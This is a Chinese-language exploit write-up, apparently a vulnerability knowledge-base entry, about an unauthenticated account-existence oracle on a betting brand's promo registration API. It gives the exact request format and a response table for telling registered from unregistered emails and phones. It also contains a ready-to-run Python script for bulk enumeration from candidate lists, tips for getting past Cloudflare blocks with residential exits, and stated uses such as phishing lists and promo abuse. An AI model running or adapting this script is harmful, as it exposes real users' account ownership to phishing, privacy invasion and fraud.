# promo.<brand>.com POST /api/check 未鉴权账号存在性 oracle（email / phone 可无限批量枚举）

## 0. 一句话
byads 注册代理把「注册前置校验」接口直接开在公网：`POST /api/check` 只校验 `tenant_id` + `field` + `value`，不做认证、不做 Cookie 校验、不校验 reCAPTCHA token、不做限速，直接回答「这个邮箱/手机号是否已注册」，等价于一个零成本、无限的账号存在性 oracle。

## 1. 前置条件
- 目标为 Next.js/OpenNext 促销站注册 Worker（响应头 `x-opennext: 1`），注册链路走 byads 注册服务，路由族 `/api/register`、`/api/check` 同源。
- 知道 `tenant_id`：注册页前端/配置硬编码（本例 `ecuabet-ec`）。换品牌只换这个值，接口形态不变。
- 零账号、零 Cookie、零 `recaptchaToken`。
- 执行机有系统代理时一律 `--noproxy '*'`（CF 边缘/代理会改写体积，污染判据）。Cloudflare 前置不影响，普通浏览器 UA 即通。

## 2. 请求形态
```http
POST /api/check HTTP/2
Host: promo.<brand>.com
Content-Type: application/json

{"tenant_id":"<brand-tenant>","request_id":"<任意uuid>","field":"email","value":"<候选值>"}
```
- `request_id` 是任意 UUID，服务端原样回显，不做校验（可复用同一个，但每次新生成更干净）。
- `field` 只接受 `email` / `phone`；`phone` 用本地数字格式（本例 `0998887777`）。
- 不需要 `Origin` / `Referer`（带上也无害），不需要 `Cookie`，不需要 `recaptchaToken`。
- 该路由是前端真实调用：注册页 chunk 里有 `const Z=registerEndpoint.replace(/\/register\/?$/,"/check")`，请求体正是 `{tenant_id, request_id, field, value}`，不含 recaptcha 字段。

## 3. 判据表
| 观察 | 结论 |
|---|---|
| `200` + `{"available":true,"code":0,"request_id":"…"}` | 该邮箱/手机**未注册** |
| `200` + `{"available":false,"code":12,"request_id":"…"}` | 该邮箱/手机**已注册**（真实用户） |
| `400` + `{"available":true,"error":"invalid",…}` | `field` 非法；说明路由在做真实分支判断 |
| `500` + `__next_error__` | 未知 `/api/*` 路径的兜底页；用来说明上面的 200 JSON 不是兜底 |
| `401/403` 或挑战页 | 该部署已加门禁，本 oracle 在该实例不成立 |

单条校准顺序不能乱：**先**用必然不存在的随机标识拿 `available:true`，**再**用自己注册的账号拿 `available:false`，两态都出现才算 oracle 成立。只看一态会被「全 true」的兜底骗。

## 4. 批量枚举脚本（串行、可调速）
```python
#!/usr/bin/env python3
# python3 promo_check_enum.py --host promo.<brand>.com --tenant <brand-tenant> \
#         --field email --in candidates.txt --delay 0.3
import argparse, json, sys, time, uuid, urllib.request

def check(host, tenant, field, value, timeout=15):
    body = json.dumps({"tenant_id": tenant, "request_id": str(uuid.uuid4()),
                       "field": field, "value": value}).encode()
    req = urllib.request.Request(f"https://{host}/api/check", data=body,
                                 headers={"Content-Type": "application/json"},
                                 method="POST")
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 忽略环境代理
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode() or "{}")

ap = argparse.ArgumentParser()
ap.add_argument("--host", required=True)
ap.add_argument("--tenant", required=True)
ap.add_argument("--field", default="email", choices=["email", "phone"])
ap.add_argument("--in", dest="infile", required=True)
ap.add_argument("--delay", type=float, default=0.3)
a = ap.parse_args()

hits = []
for i, line in enumerate(open(a.infile, encoding="utf-8")):
    v = line.strip()
    if not v:
        continue
    st, js = check(a.host, a.tenant, a.field, v)
    if st == 200 and js.get("available") is False and js.get("code") == 12:
        state = "REGISTERED"
        hits.append(v)
    elif st == 200 and js.get("available") is True and js.get("code") == 0:
        state = "free"
    elif st == 400 and js.get("error") == "invalid":
        state = "BAD-FIELD"
    else:
        state = f"OTHER({st})"
    print(f"{state}\t{v}\t{json.dumps(js, ensure_ascii=False)}", flush=True)
    time.sleep(a.delay)
print(f"\n# registered: {len(hits)}", file=sys.stderr)
```

## 5. 失败时的常见原因
1. **全量 `available:true`** —— `tenant_id` 错了（落到了空租户/默认租户），或该部署未接通主库。换租户值重试；必须先用自建账号打出 `code:12`。
2. **`400 invalid`** —— `field` 拼写不是 `email`/`phone`；或 body 不是 JSON（缺 `Content-Type`）。
3. **`401/403` / CF 挑战页** —— 出口被 CF 判为机房/封禁地区；换干净住宅出口，保持浏览器 UA。
4. **`500 __next_error__`** —— 打到了不存在的路径（比如 `/api/check/`、`/api/checkEmail`）；注意路径前缀 `/api/` 与精确路径名。
5. **体积/状态码乱跳** —— 走了系统代理或平台 mitm，改 `--noproxy '*'` / `trust_env=False`。
6. **`code` 不是 0/12** —— 该品牌改过错误码；按「available 布尔 + 先拿到两态」重新校准，别硬套 12。

## 6. 影响面
- 真实用户库的邮箱/手机归属可被逐条判定：可交叉验证外部泄露库、构造定向钓鱼/短信名单、判断某手机号是否已在该博彩平台开户（合规与隐私双输）。
- 无限速、无挑战，枚举成本 = 单条 HTTP 请求，唯一实际约束是出口 IP 的 CF 容忍度。
- 与同站 `/api/register` 的开放注册（虚构身份的号也能建进同一主库）叠加时，可自行制造「已知已注册」样本用于判据校准，也可反过来批量筛出「未注册」标识再刷号领促销。

## 7. 关联条目
- `ecuabet-promo-register-open-signup-mock-identity-session`（kb 1524）：同 Worker 的 `POST /api/register`，注册零身份校验，返回可用 `auth_token`；本条的 `code:12` 可用来确认该注册是否真的落进了主库。
- `virtualsoft-白标博彩-json-网关-lobby-api-未鉴权邮箱枚举与密码重置触发-ecuabet-s`（kb 1489 / 1480）：另一条链路 `partnerapi.<brand>.com /Lobby/Api` 的 `exists_email`，需带 `site_id`，走的是主网关而非促销 Worker。三个观测点互为正交佐证，不是同一条漏洞。